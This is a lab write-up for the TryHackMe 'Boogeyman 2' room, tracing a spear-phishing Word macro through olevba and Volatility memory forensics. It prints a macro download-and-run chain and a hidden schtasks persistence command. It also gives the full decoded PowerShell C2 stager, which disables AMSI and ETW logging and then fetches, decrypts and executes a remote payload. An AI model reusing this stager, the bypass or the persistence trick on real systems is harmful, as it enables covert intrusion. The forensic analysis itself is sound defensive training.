# Boogeyman 2 Room

<img src="images/boogeyman2.png" width="40%" alt="logo">

This is a writeup for the Boogeyman 2 room which can be found on TryHackMe.

If you want to try this room for yourself here is the link: https://tryhackme.com/room/boogeyman2

This room is about spear phishing, a dangerous phishing technique used to make phishing attacks more believable. this technique is used to steal credentials or gain access to systems. 

The Boogeyman 2 room is a continuation of the Boogeyman 1 room, however you don't need to complete the previous room to understand what's happening

## Spear Phishing

This spear phishing attack starts off with an email from **westaylor23@outlook.com**, which was sent to **maxine.beck@quicklogisticsorg.onmicrosoft.com**. In the email we can see an attached file named **Resume_WesleyTaylor.doc**

![email.png](images/email.png)

I downloaded the file and checked the md5 hash:

![md5sum_hash.png](images/md5sum_hash.png)

> 52c4384a0b9e248b95804352ebec6c5b

You should never trust random documents because they have the chance to be malicious. With word documents specifically, they have the power to run **VBA** (Visual Basic for Applications) macros on peoples machines. These macros are ment to be used for automating repetitive tasks for work. However, **VBA** also has the power to run process on a users system using applications such as **cmd** and **Powershell**.

For this room I'll be using **Olevba** to search for **VBA** macros.

![olevba.png](images/olevba.png)

We can see that this document does contain a **VBA** macro. This macro starts at **C:\ProgramData\\** and downloads **update.png** from the following link:

`https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png`

Once the file is downloaded it gets renamed to **update.js** and is saved in **C:\ProgramData\update.js**. The macro then takes the file and runs it using **wscript.exe**. **wscript.exe** is a tool that windows uses to run scripts such as **.js** and **.vba**. However, this tool can be run without having to open command prompt or dialogue boxes, making it a great option for hiding malicious actions.

Now that we know what the Word document has done to the host machine, lets see what has actually happened on the machine. For this section I will be using **Volatility** to extract the memory.

The following result was obtained using `vol -f WKSTN-2961.raw windows.cmdline.CmdLine`

![volatility_output.png](images/volatility_output.png)

We can see here that the PID process that executed the payload is **4260** and the parent PID is **1124**, and we can also see a new file named **updater.exe** which is running in the Windows Tasks folder.

At this point it's time to look at what network connections are being made.

For the following result I used `vol -f WKSTN-2961.raw windows.netscan.NetScan`

![img.png](images/ip_address_output.png)

We can see from the following image that **128.199.95.189:8080** appears when **updater.exe** is used.

Going back to the attack, we can guess that the attacker likely tried to create a scheduled task based on what we have uncovered so far. In the memory file I tried to search for **schtask** to see what would come up, and we get this result:

![img.png](images/schtask.png)

> schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))\"'

If we look closer we can see that before the **schtasks** command there is a large chunk of base64 text, and within the command we can clearly see the task is trying to decode from base64 and run it. I tried to decode the base64 code that is visible, but it turns out it's only a piece of the code. If we look at the Powershell command again we can see a base64 string is stored inside **HKCU:\Software\Microsoft\Windows\CurrentVersion\debug**. This likely indicates that the base64 we have right now also needs to be combined with the base64 stored away. 

To start I did a strings search for **CurrentVersion** and sifted through the text:

![img.png](images/currentversioncommand.png)

While sifting through the text I was able to find this:

![img_1.png](images/base64_chunks.png)

In the first line we see the same path from earlier and following that it also has more base64.

I took both of the base64 blocks and put them through CyberChef and I got this result:

![img.png](images/cyberchef_output.png)

Here is it in text format if you're interested:

>If(\$PSVersionTable.PSVersion.Major -ge 3){\$Ref=\[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');\$Ref.GetField('amsiInitFailed','NonPublic,Static').Setvalue(\$Null,\$true);\[System.Diagnostics.Eventing.EventProvider].GetField('m_enabled','NonPublic,Instance').SetValue(\[Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetField('etwProvider','NonPublic,Static').GetValue(\$null),0);};\[System.Net.ServicePointManager]::Expect100Continue=0;\$wc=New-Object System.Net.WebClient;\$u='Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko';\$ser=\$(\[Text.Encoding]::Unicode.GetString(\[Convert]::FromBase64String('aAB0AHQAcAA6AC8ALwAxADIAOAAuADEAOQA5AC4AOQA1AC4AMQA4ADkAOgA4ADAAOAAwAA==')));\$t='/news.php';\$wc.Headers.Add('User-Agent',\$u);\$wc.Proxy=\[System.Net.WebRequest]::DefaultWebProxy;\$wc.Proxy.Credentials = \[System.Net.CredentialCache]::DefaultNetworkCredentials;\$Script:Proxy = \$wc.Proxy;\$K=\[System.Text.Encoding]::ASCII.GetBytes('xF}DlXKtjZ9/zaS2>smYiUC+;-yLqQOp');\$R={\$D,\$K=\$Args;\$S=0..255;0..255|%{\$J=(\$J+\$S\[\$\_]+\$K\[\$\_%\$K.Count])%256;\$S\[\$\_],\$S\[\$J]=\$S\[\$J],\$S\[\$\_]};\$D|%{\$I=(\$I+1)%256;\$H=(\$H+\$S\[\$I])%256;\$S\[\$I],\$S\[\$H]=\$S\[\$H],\$S\[\$I];\$_-bxor\$S\[(\$S\[\$I]+\$S\[\$H])%256]}};\$wc.Headers.Add("Cookie","hlFKsAOj=YbML71kRmKeA503M8Vjs8W8W4fY=");\$data=\$wc.DownloadData(\$ser+\$t);\$iv=\$data\[0..3];\$data=\$data\[4..\$data.length];-join[Char[]](& \$R \$data (\$IV+$K))|IEX

We also have some base64 which when translated gives us the IP address we found earlier: **http\://128.199.95.189:8080**

Doing a Google search of this string reveals this is a Powershell C2 stager, it downloads an encrypted payload from a remote server, decrypts it, and then executes. If you are interested in this you can find it [here](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell).

And that's the end of the room! In the TryHackMe lab the last part was completely unecessary for the room, but i decided to look further into it because I thought it was interesting.